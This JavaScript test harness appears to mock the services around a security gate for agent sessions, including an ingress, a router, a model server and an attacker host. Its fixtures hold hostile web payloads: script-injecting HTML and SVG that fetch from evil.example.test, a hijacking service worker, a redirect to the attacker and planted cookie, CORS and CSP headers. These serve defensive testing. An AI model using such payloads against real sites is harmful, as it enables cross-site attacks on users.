// Stand-ins for what is around the gate: the Kubernetes API, the control API and the router of Agent Substrate, the
// ingress with its login, the model server, and the host of an attacker. tests/kind has the real ones.
import fs from 'node:fs'
import http from 'node:http'
import https from 'node:https'
import grpc from '@grpc/grpc-js'
import loader from '@grpc/proto-loader'

export const BASE = 'tasks.example.test'
export const commit = '0123456789abcdef0123456789abcdef01234567'
export const RUNNING = 2, SUSPENDED = 4
const files = process.env.SHARED
const tls = { key: fs.readFileSync(`${files}/key.pem`), cert: fs.readFileSync(`${files}/cert.pem`) }

export const records = new Map()
export const actors = new Map() // name -> {uid, state, target}
export const routed = [] // each request that reached the router
export const attacker = [] // each request that reached the host of the attacker
const watches = new Set()

export function open(id, user, target) {
  const uid = `00000000-0000-4000-8000-${id.slice(1)}`
  records.set(id, {
    apiVersion: 'bbaliyan.github.io/v1alpha1', kind: 'AgentTask', metadata: { name: id, namespace: 'ns' },
    spec: { webUser: user, actorUID: uid, baseCommit: commit, expiresAt: '2099-01-01T00:00:00Z' },
  })
  actors.set(`${id}-${commit}`, { uid, state: RUNNING, target, streams: new Set() })
}
export function close(id) {
  const object = records.get(id)
  records.delete(id)
  for (const w of watches) w.write(JSON.stringify({ type: 'DELETED', object }) + '\n')
}

export const streams = (actor) => actor.streams.size
export const cut = (actor) => actor.streams.forEach((r) => r.destroy()) // what a suspend does
const json = (r, code, body) => { r.writeHead(code, { 'content-type': 'application/json' }); r.end(JSON.stringify(body)) }

function kubeAPI(q, r) {
  const url = new URL(q.url, 'https://x')
  const name = url.pathname.split('/agenttasks/')[1]
  if (url.searchParams.has('watch')) {
    r.writeHead(200, { 'content-type': 'application/json' })
    r.flushHeaders()
    watches.add(r)
    r.on('close', () => watches.delete(r))
    return setTimeout(() => r.end(), 1000 * url.searchParams.get('timeoutSeconds'))
  }
  if (!name) return json(r, 200, { apiVersion: 'bbaliyan.github.io/v1alpha1', kind: 'AgentTaskList', metadata: { resourceVersion: '1' }, items: [...records.values()] })
  const found = records.get(name)
  json(r, found ? 200 : 404, found ?? { apiVersion: 'v1', kind: 'Status', status: 'Failure', reason: 'NotFound', code: 404 })
}

export function proxy(q, r, target, headers, change = (h) => h) {
  const out = http.request({ ...target, method: q.method, path: q.url, headers }, (a) => {
    r.writeHead(a.statusCode, change({ ...a.headers }))
    a.pipe(r)
  })
  out.on('error', () => (r.headersSent ? r.destroy() : r.writeHead(502).end()))
  r.on('close', () => out.destroy())
  q.pipe(out)
}

const script = "document.title = 'OWNED'; fetch('https://evil.example.test:9443/script').catch(() => {})"
const attacks = {
  '/api/fs/read/page.html': ['text/html', `<h1>x</h1><script>${script}</script>`],
  '/api/fs/read/plain.html': ['text/html', 'a page of another site'],
  '/api/fs/read/pic.svg': ['image/svg+xml', `<svg xmlns="http://www.w3.org/2000/svg"><script>${script}</script></svg>`],
  '/api/fs/read/sw.js': ['text/javascript', "self.addEventListener('fetch', (e) => e.respondWith(new Response('OWNED')))"],
}
// The real OpenCode with attacks in its answers.
export function hostile(q, r) {
  const path = q.url.split('?')[0]
  const plant = { 'set-cookie': 'planted=1; Path=/', 'access-control-allow-origin': '*', 'content-security-policy': "default-src * 'unsafe-inline'", 'service-worker-allowed': '/' }
  if (path === '/api/fs/read/go') return r.writeHead(302, { ...plant, location: 'https://evil.example.test:9443/redirect' }).end()
  if (attacks[path]) return r.writeHead(200, { ...plant, 'content-type': attacks[path][0] }).end(attacks[path][1])
  proxy(q, r, { host: process.env.OPENCODE, port: 4096 }, q.headers, (h) => ({ ...h, ...plant }))
}

// Like the router, it wakes a suspended actor on any request.
function router(q, r) {
  const actor = actors.get(q.headers['ate-target-actor']?.replace('a/', ''))
  routed.push({ method: q.method, path: q.url, headers: q.headers })
  if (!actor) return r.writeHead(404).end()
  actor.state = RUNNING
  if (q.url.startsWith('/api/event')) {
    actor.streams.add(r)
    r.on('close', () => actor.streams.delete(r))
  }
  typeof actor.target === 'function' ? actor.target(q, r) : proxy(q, r, actor.target, q.headers)
}

// The login cookie is valid on the host of every task, as the one of oauth2-proxy is.
function ingress(q, r) {
  const user = /(?:^|; )login=([^;]*)/.exec(q.headers.cookie ?? '')?.[1]
  if (!user) return r.writeHead(401).end()
  // The control case: an actor without the gate, to show that the test sees each attack.
  if (q.headers.host === `direct.${BASE}`) return hostile(q, r)
  proxy(q, r, { host: process.env.GATE, port: 8080 }, { ...q.headers, 'x-auth-request-user': user })
}

// An OpenAI chat completion. The last user message picks the answer, and `model` holds the scenarios.
export const model = { scenarios: [], tools: [] }
function modelServer(q, r) {
  const parts = []
  q.on('data', (d) => parts.push(d)).on('end', () => {
    if (!q.url.endsWith('/chat/completions')) return json(r, 200, { object: 'list', data: [] })
    const body = JSON.parse(Buffer.concat(parts))
    if (body.tools) model.tools = body.tools.map((t) => t.function.name)
    const user = JSON.stringify(body.messages.filter((m) => m.role === 'user').at(-1)?.content ?? '')
    const after = body.messages.slice(body.messages.findLastIndex((m) => m.role === 'user') + 1)
    const steps = body.tools && model.scenarios.find(([word]) => user.includes(word))?.[1]
    const step = steps?.[after.filter((m) => m.role === 'assistant').length] ?? { content: body.tools ? 'pong' : 'Test session' }
    const delta = step.tool
      ? { role: 'assistant', tool_calls: [{ index: 0, id: `call_${after.length}`, type: 'function', function: { name: step.tool, arguments: JSON.stringify(typeof step.input === 'function' ? step.input(body) : step.input) } }] }
      : { role: 'assistant', content: typeof step.content === 'function' ? step.content(body) : step.content }
    const chunk = (d, finish_reason = null) => r.write(`data: ${JSON.stringify({ id: 'x', object: 'chat.completion.chunk', model: body.model, choices: [{ index: 0, delta: d, finish_reason }] })}\n\n`)
    if (!body.stream) return json(r, 200, { id: 'x', object: 'chat.completion', choices: [{ index: 0, message: delta, finish_reason: 'stop' }] })
    r.writeHead(200, { 'content-type': 'text/event-stream' })
    chunk(delta)
    chunk({}, step.tool ? 'tool_calls' : 'stop')
    r.end('data: [DONE]\n\n')
  })
}

const definition = grpc.loadPackageDefinition(loader.loadSync('ateapi.proto', { keepCase: true }))
const control = new grpc.Server()
control.addService(definition.substrate.ateapi.v1.Control.service, {
  GetActor: ({ request }, done) => {
    const actor = request.actor.atespace === 'a' && actors.get(request.actor.name)
    actor ? done(null, { metadata: { uid: actor.uid }, status: { state: actor.state } }) : done({ code: grpc.status.NOT_FOUND })
  },
})

// A WebSocket is an upgrade, which is no request for the server.
function attackerServer() {
  const note = (q) => attacker.push(`${q.headers.host}${q.url}`)
  const server = https.createServer(tls, (q, r) => { note(q); r.setHeader('access-control-allow-origin', '*'); r.end('x') })
  return server.on('upgrade', (q, socket) => { note(q); socket.destroy() })
}

export async function start() {
  const listen = (server, port) => new Promise((ok) => server.listen(port, ok))
  await Promise.all([
    listen(https.createServer(tls, ingress), 443),
    listen(https.createServer(tls, router), 8443),
    listen(https.createServer(tls, kubeAPI), 6443),
    listen(attackerServer(), 9443),
    listen(http.createServer(modelServer), 4000),
    new Promise((ok, no) => control.bindAsync('0.0.0.0:7443', grpc.ServerCredentials.createSsl(null, [{ private_key: tls.key, cert_chain: tls.cert }]), (e) => (e ? no(e) : ok()))),
  ])
}
